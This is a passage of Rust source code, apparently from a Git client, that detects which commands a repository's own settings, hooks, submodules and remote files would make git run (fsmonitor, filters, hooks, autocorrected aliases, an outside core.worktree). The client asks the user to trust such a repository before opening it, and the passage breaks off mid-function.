//! Which repositories may run their own commands. A repository's own settings
//! (`.git/config`, the files it includes) and its hooks (`.git/hooks`) can name programs that git
//! runs while it only reads: a `.gitattributes` filter runs on `git status`, `core.fsmonitor` on
//! every command that looks at the working tree, `post-index-change` whenever git refreshes the
//! index. With `git` in a terminal that happens when the user types a command; CtrlGit reads a
//! repository as soon as it opens it, and again on every refresh. So a repository downloaded as
//! an archive, or copied from someone else, could run anything just by being opened.
//!
//! [`commands_run_by`] lists those commands without running any (`git config --list` runs
//! nothing). The app opens a repository that has some only once the user said to trust it
//! (`ctrlgit.security.trustedRepositories`, by [`trust_key`], so the worktrees of a repository
//! share its answer). Repositories without such commands, the common case, open directly.
//!
//! Counted with them, because git then works or connects where the repository chose: a
//! `core.worktree` that takes git's working tree out of the folder opened (git checks files out
//! and deletes them there), and a remote URL or URL rewrite that reads as an option.
//!
//! Not counted, because they are the user's own or well known: the user's global and system
//! settings; the Git LFS filters and hooks exactly as `git lfs install` writes them; a hook
//! identical to the one in the user's `init.templateDir`; a credential helper that is a plain
//! name (git runs `git credential-<name>` from the PATH; any other line, git runs with the
//! shell).

use std::collections::HashSet;
use std::path::{Path, PathBuf};
use std::sync::Mutex;
use std::sync::atomic::{AtomicUsize, Ordering};

/// A command a repository would have git run: where it is set, and what it runs.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct RepoCommand {
    /// `core.fsmonitor`, `filter.evil.clean`, `hook post-index-change`, ...
    pub source: String,
    /// The command, or the hook's file.
    pub command: String,
    /// What it is, decided here from the setting's real key: the source is only what the
    /// question shows, and a subsection may hold anything (`hook.x: alias.y.command`).
    pub kind: CommandKind,
}

/// What a [`RepoCommand`] is, for the trust question: it shows every command and only the first
/// aliases, and says what a `core.worktree` elsewhere does. Read from the key git lists, never
/// from the source shown (release review of 2026-12-06, B1 and B2: a subsection with
/// `": alias."` in it hid a hook among the aliases left out, and a key cut at its sixth byte
/// inside a character closed the app).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum CommandKind {
    /// A setting git runs a command for, a hook, a remote file, or what could not be read:
    /// always shown.
    Runs,
    /// An alias (section `alias`, any case), listed only because the user's `help.autoCorrect`
    /// runs git's guess, which may be any alias. An alias git calls on its own
    /// (`alias.remote-<x>` for a remote helper it lacks) is [`CommandKind::Runs`].
    Alias,
    /// `core.worktree` taking git's working tree to another folder: no command, but git checks
    /// files out and discards them there.
    WorkingTreeElsewhere,
}

/// The name a repository is trusted under: its shared Git folder (`.git`, the same for all its
/// linked worktrees), canonical. When its worktrees have settings of their own
/// (`config.worktree`, of the main one or of a linked one), what the question listed in one is
/// not what the other runs (code review 2026-11-25, C1): then a linked worktree is trusted on
/// its own, under its own Git folder.
///
/// A folder whose `.git` leads to no Git folder CtrlGit can read (a link that leads nowhere, a
/// FIFO, a file that names no folder or is no `gitdir:` file) is asked about under that `.git`,
/// as an empty `.git` folder is: [`commands_run_by`] says its settings could not be read (screen
/// tests of 2026-12-01, defect 3: it opened half-read without a question). `None` when `root`
/// has no `.git`: an `lstat` more, only then.
pub fn trust_key(root: &str) -> Option<String> {
    let Some(dirs) = crate::git::gitdir::resolve_git_dirs(Path::new(root)) else {
        let dot_git = Path::new(root).join(".git");
        return std::fs::symlink_metadata(&dot_git)
            .is_ok()
            .then(|| dunce_canonical(Path::new(root)).join(".git"))
            .map(|key| key.to_string_lossy().into_owned());
    };
    let linked = dirs.git_dir != dirs.common_dir;
    let per_worktree = has_settings(&dirs.git_dir.join("config.worktree"))
        || has_settings(&dirs.common_dir.join("config.worktree"));
    let key = if linked && per_worktree {
        dunce_canonical(&dirs.git_dir)
    } else {
        dunce_canonical(&dirs.common_dir)
    };
    Some(key.to_string_lossy().into_owned())
}

/// The name what was found of the commands of the working tree at `root` is kept under for the
/// session: its own Git folder, canonical (each worktree has settings of its own). `None` when
/// `root` is not a working tree.
pub fn check_key(root: &str) -> Option<String> {
    let dirs = crate::git::gitdir::resolve_git_dirs(Path::new(root))?;
    Some(
        dunce_canonical(&dirs.git_dir)
            .to_string_lossy()
            .into_owned(),
    )
}

/// Whether `key` (a [`trust_key`]) is among the trusted ones.
pub fn is_trusted(trusted: &[String], key: &str) -> bool {
    trusted.iter().any(|t| same_path(t, key))
}

/// The commands the repository at `root` would have git run, from its own settings and hooks.
/// Empty for an ordinary repository. Runs nothing: one `git config --list` per repository, and a
/// look at its hooks folder and its index.
///
/// Its submodules count too, at any depth: git runs in them while CtrlGit only reads the
/// repository (the state of a submodule moved off its recorded commit is read with a `git
/// status` inside it), and a fetch goes into them (`fetch.recurseSubmodules`), with their own
/// settings and hooks. A submodule is what git takes for one (code review 2026-12-01, C2): a
/// folder `.gitmodules` lists or the index records as a gitlink (a repository embedded with
/// `git add`, which `git fetch` enters as well), when its `.git` is there; and every Git folder
/// under `modules/` of the Git folder, checked out or not (git fetches into one not checked out
/// when a commit fetched changes its gitlink, Git 2.36+), at any depth.
///
/// A repository counts only through the `.git` git takes (C1): a `.git` git skips (an empty
/// folder, a `HEAD` git does not take) is said not read, which asks.
pub fn commands_run_by(root: &str) -> Vec<RepoCommand> {
    let top = Path::new(root);
    let common_dir =
        crate::git::gitdir::resolve_git_dirs(top).map(|dirs| dunce_canonical(&dirs.common_dir));
    let opened = Opened {
        top,
        common_dir: common_dir.as_deref(),
        read: Mutex::new(ReadSoFar::default()),
        folders_looked_at: AtomicUsize::new(0),
    };
    let mut found = Vec::new();
    collect_commands(&opened, top, 0, &mut found);
    found
}

/// The repository opened, which the sources of the commands found are shown from, and what the
/// check has read of it so far.
struct Opened<'a> {
    /// Its working tree.
    top: &'a Path,
    /// Its common Git folder, canonical: the Git folders of `modules/` are shown from it.
    common_dir: Option<&'a Path>,
    /// What was read: each repository once, whatever leads to it twice (two submodules sharing
    /// a Git folder, a link under `modules/` back to a folder above).
    read: Mutex<ReadSoFar>,
    /// The folders under `modules/` looked at, of every repository read.
    folders_looked_at: AtomicUsize,
}

/// The repositories [`commands_run_by`] read so far, canonical.
#[derive(Default)]
struct ReadSoFar {
    /// The working trees read.
    working_trees: HashSet<PathBuf>,
    /// The Git folders read, with a working tree or alone.
    git_folders: HashSet<PathBuf>,
    /// How many reads: each a git process.
    reads: usize,
}

/// Whether the repository is read now: a working tree `working_tree` (with its Git folder
/// `git_dir`) not read yet, or, without one, a Git folder `git_dir` read in no way yet; and fewer
/// than [`MAX_REPOSITORIES_READ`] read. A Git folder read alone first is read again with its
/// working tree, which has what it lacks (its submodules, a hooks folder of the working tree).
/// When there are too many, it is said not read (`found`).
fn read_first_time(
    opened: &Opened<'_>,
    working_tree: Option<&Path>,
    git_dir: &Path,
    named: &dyn Fn(&str) -> String,
    found: &mut Vec<RepoCommand>,
) -> bool {
    let mut read = opened.read.lock().unwrap_or_else(|e| e.into_inner());
    let git_dir = dunce_canonical(git_dir);
    let first = match working_tree {
        Some(working_tree) => !read.working_trees.contains(&dunce_canonical(working_tree)),
        None => !read.git_folders.contains(&git_dir),
    };
    if !first {
        return false;
    }
    if read.reads >= MAX_REPOSITORIES_READ {
        found.push(RepoCommand {
            source: named("settings"),
            command: format!(
                "(could not be read: more than {MAX_REPOSITORIES_READ} repositories and submodule Git folders)"
            ),
            kind: CommandKind::Runs,
        });
        return false;
    }
    read.reads += 1;
    if let Some(working_tree) = working_tree {
        read.working_trees.insert(dunce_canonical(working_tree));
    }
    read.git_folders.insert(git_dir);
    true
}

/// How many repositories (the one opened and its submodules' Git folders) the check reads at
/// most: each is a git process.
const MAX_REPOSITORIES_READ: usize = 1000;

/// How long a git the check starts may take before it is stopped and its repository said not
/// read: git waits for good on a FIFO the settings include.
const READ_TIMEOUT: std::time::Duration = std::time::Duration::from_secs(10);

/// How deep submodules of submodules are looked into; deeper ones are said not read.
const MAX_SUBMODULE_DEPTH: usize = 16;

/// A repository [`collect_commands`] reads: a working tree, or a Git folder of `modules/` that
/// may have none.
enum Repository {
    WorkingTree(PathBuf),
    GitFolder(PathBuf),
}

/// The commands of the repository at `dir` into `found`, then those of its submodules.
fn collect_commands(opened: &Opened<'_>, dir: &Path, depth: usize, found: &mut Vec<RepoCommand>) {
    let shown = dir
        .strip_prefix(opened.top)
        .ok()
        .filter(|rest| !rest.as_os_str().is_empty())
        .map(|rest| format!("submodule {}: ", rest.to_string_lossy().replace('\\', "/")));
    let named = |source: &str| match &shown {
        Some(prefix) => format!("{prefix}{source}"),
        None => source.to_string(),
    };
    // The Git folder named, never found by looking up from `dir`: git would go on to a
    // repository holding it (the one opened) when it refuses this one (its folders not
    // readable, as an archive can leave them), and would skip it when its owner is another user
    // (`safe.directory`), listing settings that are not its own.
    let dirs = crate::git::gitdir::resolve_git_dirs(dir);
    // A `commondir` there but not read (over 1 MiB, not UTF-8, a FIFO): the settings and hooks
    // git uses are in the folder it names, which is not known, and every git started here reads
    // it, waiting for good on a FIFO. Not read is not safe, and no git runs (U1, and the
    // counter-review of phase 5b).
    if dirs.as_ref().is_some_and(|d| {
        d.common_dir == d.git_dir && crate::git::gitdir::common_dir_unread(&d.git_dir)
    }) {
        push_unread_commondir(&named, found);
        return;
    }
    // The `.git` git takes, or none (code review 2026-12-01, C1): git skips a `.git` folder that
    // is no Git directory and takes the folder itself for a bare repository, or goes on to the
    // repository above; `git --git-dir=<that .git> config --list` lists nothing of its own and
    // exits 0. Not read is not safe.
    let dirs = match dirs {
        Some(dirs)
            if crate::git::exec::dot_git_of(dir) == crate::git::exec::DotGit::Taken
                && crate::git::exec::git_directory(&dirs.git_dir) == Some(true) =>
        {
            dirs
        }
        _ => {
            // A permission is said as such: an archive or a copy can leave the `.git` closed to
            // the user, and "not a Git folder" sent them looking for a broken repository
            // (review 2026-12-01b, B7).
            let why = if access_denied(&dir.join(".git")) {
                "(could not be read: permission denied on its .git)"
            } else {
                "(could not be read: its .git is not a Git folder Git uses)"
            };
            found.push(RepoCommand {
                source: named("settings"),
                command: why.to_string(),
                kind: CommandKind::Runs,
            });
            return;
        }
    };
    if !read_first_time(opened, Some(dir), &dirs.git_dir, &named, found) {
        return;
    }
    let entries = read_git_folder(opened, &named, &dirs, Some(dir), found);

    let sha1 = !entries.iter().any(|e| {
        e.scope == "local"
            && e.key.eq_ignore_ascii_case("extensions.objectformat")
            && !e.value.eq_ignore_ascii_case("sha1")
    });
    let subs = checked_out_submodules(dir, &dirs, sha1, &named, found);
    // Each Git folder of `modules/` once: one a submodule checked out uses is read with it.
    let read_with_their_working_tree: HashSet<PathBuf> = subs
        .iter()
        .filter_map(|sub| crate::git::gitdir::resolve_git_dirs(sub))
        .map(|sub_dirs| dunce_canonical(&sub_dirs.git_dir))
        .collect();
    let mut repositories: Vec<Repository> = subs.into_iter().map(Repository::WorkingTree).collect();
    // `modules/` is a folder of each worktree's own Git folder: a linked worktree's submodules
    // are under `<common>/worktrees/<id>/modules` (counter-review of phase 1).
    let mut modules = vec![dirs.git_dir.join("modules")];
    if dirs.common_dir != dirs.git_dir {
        modules.push(dirs.common_dir.join("modules"));
    }
    repositories.extend(
        module_git_folders(opened, &modules, &named, found)
            .into_iter()
            .filter(|folder| !read_with_their_working_tree.contains(&dunce_canonical(folder)))
            .map(Repository::GitFolder),
    );
    collect_nested(opened, &repositories, depth, &named, found);
}

/// Whether the user may not read `dot_git` (a `.git` folder or file) or the `HEAD` of a `.git`
/// folder: the system says "permission denied". Links are followed, as git follows them. Only a
/// regular file is opened: a FIFO there would be waited on for good. A few probes, only for a
/// `.git` git does not use.
fn access_denied(dot_git: &Path) -> bool {
    let denied = |error: &std::io::Error| error.kind() == std::io::ErrorKind::PermissionDenied;
    let file_denied = |file: &Path| match std::fs::metadata(file) {
        Ok(meta) => meta.is_file() && std::fs::File::open(file).is_err_and(|e| denied(&e)),
        Err(error) => denied(&error),
    };
    match std::fs::metadata(dot_git) {
        Ok(meta) if meta.is_dir() => {
            std::fs::read_dir(dot_git).is_err_and(|e| denied(&e))
                || file_denied(&dot_git.join("HEAD"))
        }
        Ok(_) => file_denied(dot_git),
        Err(error) => denied(&error),
    }
}

/// [`collect_in_groups`] for the submodules of a repository read at `depth`; deeper than
/// [`MAX_SUBMODULE_DEPTH`], they are said not read (`found`).
fn collect_nested(
    opened: &Opened<'_>,
    repositories: &[Repository],
    depth: usize,
    named: &dyn Fn(&str) -> String,
    found: &mut Vec<RepoCommand>,
) {
    if repositories.is_empty() {
        return;
    }
    if depth >= MAX_SUBMODULE_DEPTH {
        found.push(RepoCommand {
            source: named("submodules"),
            command: format!(
                "(could not be read: submodules nested more than {MAX_SUBMODULE_DEPTH} deep)"
            ),
            kind: CommandKind::Runs,
        });
        return;
    }
    collect_in_groups(opened, repositories, depth + 1, found);
}

/// The commands of `repositories` into `found`, a few at a time: each costs a git process, slow
/// to start where an antivirus looks at it.
fn collect_in_groups(
    opened: &Opened<'_>,
    repositories: &[Repository],
    depth: usize,
    found: &mut Vec<RepoCommand>,
) {
    for group in repositories.chunks(SUBMODULES_AT_ONCE) {
        let results: Vec<Vec<RepoCommand>> = std::thread::scope(|scope| {
            let handles: Vec<_> = group
                .iter()
                .map(|repository| {
                    scope.spawn(move || {
                        let mut of_sub = Vec::new();
                        match repository {
                            Repository::WorkingTree(sub) => {
                                collect_commands(opened, sub, depth, &mut of_sub)
                            }
                            Repository::GitFolder(folder) => {
                                collect_git_folder(opened, folder, depth, &mut of_sub)
                            }
                        }
                        of_sub
                    })
                })
                .collect();
            handles
                .into_iter()
                .zip(group)
                .map(|(handle, repository)| {
                    // Not read is not safe: the user is asked.
                    handle.join().unwrap_or_else(|_| {
                        let place = match repository {
                            Repository::WorkingTree(path) | Repository::GitFolder(path) => path,
                        };
                        vec![RepoCommand {
                            source: "submodule".to_string(),
                            command: format!(
                                "{} (its settings could not be read)",
                                place.display()
                            ),
                            kind: CommandKind::Runs,
                        }]
                    })
                })
                .collect()
        });
        found.extend(results.into_iter().flatten());
    }
}

/// The commands of the Git folder `folder` of `modules/` (a submodule's, checked out or not:
/// a fetch goes into it), then those of the Git folders of its own `modules/`.
fn collect_git_folder(
    opened: &Opened<'_>,
    folder: &Path,
    depth: usize,
    found: &mut Vec<RepoCommand>,
) {
    let canonical = dunce_canonical(folder);
    let place = opened
        .common_dir
        .and_then(|common| canonical.strip_prefix(common).ok())
        .unwrap_or(&canonical)
        .to_string_lossy()
        .replace('\\', "/");
    let prefix = format!("submodule Git folder {place}: ");
    let named = |source: &str| format!("{prefix}{source}");
    // A folder of `modules/` git writes has no `commondir`; one that names another folder is not
    // one CtrlGit reads.
    if crate::git::exec::git_directory(folder) != Some(true)
        || std::fs::symlink_metadata(folder.join("commondir")).is_ok()
    {
        for source in ["settings", "hooks"] {
            found.push(RepoCommand {
                source: named(source),
                command: "(could not be read: a Git folder there names another one in its commondir file)".to_string(),
                kind: CommandKind::Runs,
            });
        }
        return;
    }
    if !read_first_time(opened, None, folder, &named, found) {
        return;
    }
    let dirs = crate::git::gitdir::GitDirs {
        git_dir: folder.to_path_buf(),
        common_dir: folder.to_path_buf(),
    };
    read_git_folder(opened, &named, &dirs, None, found);
    let nested: Vec<Repository> =
        module_git_folders(opened, &[folder.join("modules")], &named, found)
            .into_iter()
            .map(Repository::GitFolder)
            .collect();
    collect_nested(opened, &nested, depth, &named, found);
}

/// "Could not be read" for the settings and the hooks of a repository whose Git folder is not
/// known.
fn push_unread_commondir(named: &dyn Fn(&str) -> String, found: &mut Vec<RepoCommand>) {
    let unread = "(could not be read: its commondir file is not one CtrlGit reads)";
    for source in ["settings", "hooks"] {
        found.push(RepoCommand {
            source: named(source),
            command: unread.to_string(),
            kind: CommandKind::Runs,
        });
    }
}

/// The commands of the repository whose Git folders are `dirs` (its working tree
/// `working_tree`, if it has one): its own settings, hooks set off by them, remote files and
/// hooks. Returns the settings git lists for it, in every scope.
fn read_git_folder(
    opened: &Opened<'_>,
    named: &dyn Fn(&str) -> String,
    dirs: &crate::git::gitdir::GitDirs,
    working_tree: Option<&Path>,
    found: &mut Vec<RepoCommand>,
) -> Vec<Entry> {
    // Without Windows' `\\?\` prefix, which git may not take.
    let git_dir = format!(
        "--git-dir={}",
        crate::git::discover::simplify_verbatim_path(dirs.git_dir.clone()).display()
    );
    let listing = crate::git::exec::git_exec_bytes_within(
        working_tree.unwrap_or(opened.top),
        &[
            git_dir.as_str(),
            "config",
            "--list",
            "--show-scope",
            "--includes",
            "-z",
        ],
        READ_TIMEOUT,
    );
    let listed = listing.is_ok();
    let entries = parse_scoped_listing(&listing.unwrap_or_default());
    // Not read is not safe (code review 2026-11-25, C1): git may skip a Git directory it cannot
    // use (`core.repositoryformatversion=1` with an unknown `extensions.*`), listing none of its
    // settings and still exiting 0, while the in-process reads open it and its filters run.
    let own_listed = entries.iter().any(|e| e.scope == "local");
    let remotes = remotes_defined(&entries);
    if !listed || (!own_listed && has_settings(&dirs.common_dir.join("config"))) {
        found.push(RepoCommand {
            source: named("settings"),
            command: "(could not be read)".to_string(),
            kind: CommandKind::Runs,
        });
    }

    // With the user's own `help.autoCorrect` running git's guess (code review 2026-12-01, A1),
    // git runs the repository's alias closest to a command it does not know (`git remote-foo`
    // for a URL `foo::…`), any alias.
    let aliases_run = autocorrect_runs(&entries);
    let rules_working_tree = working_tree.unwrap_or(opened.top);
    found.extend(
        entries
            .iter()
            .filter(|e| e.scope == "local" || e.scope == "worktree")
            .filter_map(|e| {
                let kind =
                    if runs_a_command_in(Some(rules_working_tree), &remotes, &e.key, &e.value) {
                        CommandKind::Runs
                    } else if aliases_run && is_alias(e) {
                        CommandKind::Alias
                    } else {
                        return None;
                    };
                Some(RepoCommand {
                    source: named(&e.key),
                    command: e.value.clone(),
                    kind,
                })
            }),
    );
    if let Some(dir) = working_tree
        && let Some(elsewhere) = working_tree_elsewhere(dir, &entries)
    {
        found.push(RepoCommand {
            source: named(&elsewhere.source),
            ..elsewhere
        });
    }
    found.extend(
        hooks_set_off_here(&entries)
            .into_iter()
            .map(|hook| RepoCommand {
                source: named(&hook.source),
                ..hook
            }),
    );

    // Remotes defined by a file of the Git folder (`branches/<name>`, `remotes/<name>`, as git
    // did before its settings had remotes; it still reads them): a push to one runs what the
    // file names, a repository that came with this one included (counter-review of the
    // follow-up of phase 1). Any such file counts.
    found.extend(
        legacy_remote_files(&dirs.common_dir)
            .into_iter()
            .map(|remote| RepoCommand {
                source: named(&remote.source),
                ..remote
            }),
    );

    // Hooks: those of the folder git runs them from.
    if let Some(hooks) = hooks_folder(&entries, dirs, working_tree) {
        // The user's template only: one the repository names in its own settings would hide
        // the hooks it copied there (phase 1 of the restructuring plan); that setting is listed
        // itself.
        let template_hooks = entries
            .iter()
            .rev()
            .filter(|e| e.scope != "local" && e.scope != "worktree")
            .find(|e| e.key.eq_ignore_ascii_case("init.templatedir"))
            .map(|e| crate::ssh::expand_home(&e.value).join("hooks"))
            .or_else(|| {
                std::env::var_os("GIT_TEMPLATE_DIR").map(|d| PathBuf::from(d).join("hooks"))
            });
        found.extend(
            hooks_in(opened.top, &hooks, template_hooks.as_deref())
                .into_iter()
                .map(|hook| RepoCommand {
                    source: named(&hook.source),
                    ..hook
                }),
        );
    }
    entries
}

/// The folder git runs this repository's hooks from, when the check lists them: the Git
/// folder's `hooks`, unless `core.hooksPath` is set (its last value that is not empty). Set by
/// the repository, it is listed with its settings. Set by the user (global, system) to a
/// relative path, it is a folder of each working tree (githooks(5): relative to where the hooks
/// run, the top of the working tree; the Git folder without one), so the hooks there are the
/// repository's, the ones it tracks included (code review 2026-12-01, M2). Set by the user to
/// an absolute path (`~/` and `%(prefix)/` included), the hooks are the user's own.
fn hooks_folder(
    entries: &[Entry],
    dirs: &crate::git::gitdir::GitDirs,
    working_tree: Option<&Path>,
) -> Option<PathBuf> {
    let Some(set) = entries
        .iter()
        .rev()
        .find(|e| e.key.eq_ignore_ascii_case("core.hookspath") && !e.value.trim().is_empty())
    else {
        return Some(dirs.common_dir.join("hooks"));
    };
    if set.scope == "local" || set.scope == "worktree" {
        return None;
    }
    // `:(optional)` only says the folder may be missing (Git 2.52).
    let value = set.value.strip_prefix(":(optional)").unwrap_or(&set.value);
    let path = Path::new(value);
    if value.starts_with('~')
        || value.starts_with("%(prefix)")
        || path.has_root()
        || path.is_absolute()
    {
        return None;
    }
    Some(working_tree.unwrap_or(&dirs.git_dir).join(path))
}

/// Whether git, with this effective `help.autoCorrect` (its last value in any scope: the user's
/// global one counts), runs the command it guesses.
fn autocorrect_runs(entries: &[Entry]) -> bool {
    entries
        .iter()
        .rev()
        .find(|e| e.key.eq_ignore_ascii_case("help.autocorrect"))
        // Written without `=`, git reads it as true: it runs the guess.
        .is_some_and(|e| e.bare || crate::trust_keys::autocorrect_runs_the_guess(&e.value))
}

/// Whether `entry` defines an alias (`alias.<name>`, or `alias.<name>.command`), with a command.
fn is_alias(entry: &Entry) -> bool {
    entry
        .key
        .get(..6)
        .is_some_and(|section| section.eq_ignore_ascii_case("alias."))
        && !entry.value.trim().is_empty()
}

/// The submodules of the working tree at `dir` (Git folders `dirs`) checked out: the folders
/// `.gitmodules` lists and the gitlinks of the index, inside the working tree, with a `.git`.
/// An index that is not a file CtrlGit reads without waiting is said not read (`found`).
fn checked_out_submodules(
    dir: &Path,
    dirs: &crate::git::gitdir::GitDirs,
    sha1: bool,
    named: &dyn Fn(&str) -> String,
    found: &mut Vec<RepoCommand>,
) -> Vec<PathBuf> {
    let mut paths = submodule_paths(dir);
    match index_gitlinks(dir, dirs, sha1) {
        Some(gitlinks) => paths.extend(gitlinks),
        None => found.push(RepoCommand {
            source: named("index"),
            command: "(could not be read: its gitlinks are submodules a fetch goes into)"
                .to_string(),
            kind: CommandKind::Runs,
        }),
    }
    let mut seen = HashSet::new();
    paths
        .into_iter()
        // Inside this working tree (a path from `.gitmodules` is the repository's to choose),
        // and checked out: its `.git` is there.
        .filter(|path| {
            !Path::new(path).components().any(|part| {
                matches!(
                    part,
                    std::path::Component::ParentDir
                        | std::path::Component::RootDir
                        | std::path::Component::Prefix(_)
                )
            })
        })
        .filter(|path| seen.insert(path.clone()))
        .map(|path| dir.join(path))
        .filter(|sub| sub.join(".git").exists())
        .collect()
}

/// The paths of the gitlinks of the index of the working tree at `dir` (any stage), read in
/// process; with `git ls-files --stage` when gix does not read it, or the repository's objects
/// are not SHA-1 (`sha1` false: gix is built for SHA-1 only).
/// `None` when an index or a shared index (`sharedindex.*`, of a split index) is there but is not
/// a regular file: opened, a FIFO would be waited on for good. Nothing for a repository without
/// an index. One listing of the Git folder and a read of the index.
fn index_gitlinks(
    dir: &Path,
    dirs: &crate::git::gitdir::GitDirs,
    sha1: bool,
) -> Option<Vec<String>> {
    let index = dirs.git_dir.join("index");
    let regular = |path: &Path| std::fs::metadata(path).is_ok_and(|meta| meta.is_file());
    match std::fs::symlink_metadata(&index) {
        Err(_) => return Some(Vec::new()),
        Ok(_) if !regular(&index) => return None,
        Ok(_) => {}
    }
    let shared_not_files = std::fs::read_dir(&dirs.git_dir)
        .into_iter()
        .flatten()
        .flatten()
        .filter(|entry| {
            entry
                .file_name()
                .to_string_lossy()
                .starts_with("sharedindex.")
        })
        .any(|entry| !regular(&entry.path()));
    if shared_not_files {
        return None;
    }
    if sha1
        && let Ok(file) = gix::index::File::at(
            &index,
            gix::hash::Kind::Sha1,
            true,
            gix::index::decode::Options::default(),
        )
    {
        return Some(
            file.entries()
                .iter()
                .filter(|entry| entry.mode == gix::index::entry::Mode::COMMIT)
                .map(|entry| entry.path(&file).to_string())
                .collect(),
        );
    }
    let git_dir = format!(
        "--git-dir={}",
        crate::git::discover::simplify_verbatim_path(dirs.git_dir.clone()).display()
    );
    let listing = crate::git::exec::git_exec_bytes_within(
        dir,
        &[git_dir.as_str(), "ls-files", "--stage", "-z"],
        READ_TIMEOUT,
    )
    .ok()?;
    Some(
        listing
            .split(|byte| *byte == 0)
            .filter_map(|line| {
                let line = std::str::from_utf8(line).ok()?;
                let (info, path) = line.split_once('\t')?;
                info.starts_with("160000 ").then(|| path.to_string())
            })
            .collect(),
    )
}

/// The Git folders under the folders `modules` (`modules/` of a Git folder, where git keeps its
/// submodules': `modules/<name>`; a name may hold `/`, so a folder there that is no Git folder is
/// looked into): a folder that is one, or may be (its `commondir` not read), is not looked into
/// further (its own `modules/` is its own). At most [`MAX_MODULES_DEPTH`] folders deep, and
/// [`MAX_MODULES_LOOKED_AT`] folders in all for the whole check: past that the rest is said not
/// read (`found`). One listing per folder and a few `stat`s per folder found.
fn module_git_folders(
    opened: &Opened<'_>,
    modules: &[PathBuf],
    named: &dyn Fn(&str) -> String,
    found: &mut Vec<RepoCommand>,
) -> Vec<PathBuf> {
    let mut git_folders = Vec::new();
    let mut too_deep = false;
    let mut to_look: Vec<(PathBuf, usize)> = modules.iter().map(|m| (m.clone(), 0)).collect();
    while let Some((folder, depth)) = to_look.pop() {
        let Ok(read) = std::fs::read_dir(&folder) else {
            continue;
        };
        let mut entries: Vec<PathBuf> = read
            .flatten()
            .filter(|entry| {
                // Links followed, as git follows them.
                std::fs::metadata(entry.path()).is_ok_and(|meta| meta.is_dir())
            })
            .map(|entry| entry.path())
            .collect();
        entries.sort();
        for entry in entries.into_iter().rev() {
            if opened.folders_looked_at.fetch_add(1, Ordering::Relaxed) >= MAX_MODULES_LOOKED_AT {
                found.push(RepoCommand {
                    source: named("modules"),
                    command: format!(
                        "(could not be read: more than {MAX_MODULES_LOOKED_AT} folders under modules/)"
                    ),
                    kind: CommandKind::Runs,
                });
                return git_folders;
            }
            if crate::git::exec::git_directory(&entry) != Some(false) {
                git_folders.push(entry);
            } else if depth + 1 < MAX_MODULES_DEPTH {
                to_look.push((entry, depth + 1));
            } else {
                too_deep = true;
            }
        }
    }
    if too_deep {
        found.push(RepoCommand {
            source: named("modules"),
            command: format!(
                "(could not be read: folders more than {MAX_MODULES_DEPTH} deep under modules/)"
            ),
            kind: CommandKind::Runs,
        });
    }
    git_folders.sort();
    git_folders.dedup();
    git_folders
}

/// How many folders deep [`module_git_folders`] looks under `modules/` (a submodule's name with
/// that many `/`); deeper ones are said not read.
const MAX_MODULES_DEPTH: usize = 16;

/// How many folders under `modules/` [`module_git_folders`] looks at, at most, in one check.
const MAX_MODULES_LOOKED_AT: usize = 4096;

/// The repository's own `core.worktree` (its settings, a worktree's `config.worktree`), when it
/// takes git's working tree out of `dir`, the folder opened (code review 2026-11-26, C3): git
/// then checks the branch's files out there (a login script in the user's home) and a discard
/// deletes files there, while CtrlGit shows `dir`. Relative to the Git folder, as git reads it
/// (git changes into the Git folder, then into the value). Every value of its own counts, not
/// only the last: git reads `core.worktree` from the settings file itself, not from the files
/// it includes, so the last value of the listing may not be git's. A linked worktree takes it
/// only from its `config.worktree` (git leaves the shared one's out there). The one git writes
/// for a submodule (`../../../<path>` in `.git/modules/<name>/config`) leads back to `dir`, and
/// is not counted. A value that leads nowhere is counted too: not read is not safe.
fn working_tree_elsewhere(dir: &Path, entries: &[Entry]) -> Option<RepoCommand> {
    let dirs = crate::git::gitdir::resolve_git_dirs(dir)?;
    let linked = dirs.git_dir != dirs.common_dir;
    let opened = std::fs::canonicalize(dir).ok()?;
    entries
        .iter()
        .filter(|e| e.scope == "worktree" || (e.scope == "local" && !linked))
        .filter(|e| e.key.eq_ignore_ascii_case("core.worktree") && !e.value.is_empty())
        .find_map(|entry| {
            let set = PathBuf::from(&entry.value);
            let set = if set.is_absolute() {
                set
            } else {
                dirs.git_dir.join(set)
            };
            let reached = reached(&set);
            if reached.as_deref() == Some(opened.as_path()) {
                return None;
            }
            let shown = reached.map_or_else(|| set.clone(), |path| dunce_canonical(&path));
            // CtrlGit's words and the folder first, the repository's value last: a line too long
            // to show is cut at its end, which must never be where Git works (Windows
            // verification of 2026-12-02: a long value hid it).
            Some(RepoCommand {
                source: entry.key.clone(),
                command: format!(
                    "Git checks this repository's files out and discards them in {}, not in the folder opened (set to {})",
                    shown.display(),
                    entry.value
                ),
                kind: CommandKind::WorkingTreeElsewhere,
            })
        })
}

/// The remotes the settings define, in every scope: a push destination that names none of
/// them is a URL to git. As git decides: a name is a remote only when its `url` is set (the last
/// value not emptied; git's `valid_remote`) or its `vcs` (git then runs `git remote-<vcs>`, never
/// a push to a folder); any other key (`remote.<name>.prune`) makes none, and a name with only
/// such a key is still a URL (counter-review of the follow-up of phase 1:
/// `remote.vendor.git.prune` hid `branch.main.remote = vendor.git`). git ignores every key of a
/// name that starts with `/` ("config remote shorthand cannot begin with '/'").
fn remotes_defined(entries: &[Entry]) -> Vec<String> {
    // Per name: its url set, its vcs set.
    let mut names: Vec<(String, bool, bool)> = Vec::new();
    for entry in entries {
        let Some((name, field)) = entry
            .key
            .strip_prefix("remote.")
            .and_then(|rest| rest.rsplit_once('.'))
        else {
            continue;
        };
        if (field != "url" && field != "vcs") || name.starts_with('/') {
            continue;
        }
        let at = match names.iter().position(|(known, _, _)| known == name) {
            Some(at) => at,
            None => {
                names.push((name.to_string(), false, false));
                names.len() - 1
            }
        };
        let set = !entry.value.trim().is_empty();
        if field == "url" {
            names[at].1 = set;
        } else if set {
            names[at].2 = true;
        }
    }
    names
        .into_iter()
        .filter(|(_, url, vcs)| *url || *vcs)
        .map(|(name, _, _)| name)
        .collect()
}

/// The files of `branches/` and `remotes/` in the Git folder `common_dir`, each a remote git
/// still reads: its source names the file, its command is the file's first line (the URL). Each
/// read as a small regular file (`contained::read_small_file`): one that is not (a FIFO, a link
/// to a device, over 1 MiB) or cannot be read counts as not read, never waited on nor read
/// without end (code review 2026-12-01, M3).
fn legacy_remote_files(common_dir: &Path) -> Vec<RepoCommand> {
    let mut found = Vec::new();
    for folder in ["branches", "remotes"] {
        let Ok(read) = std::fs::read_dir(common_dir.join(folder)) else {
            continue;
        };
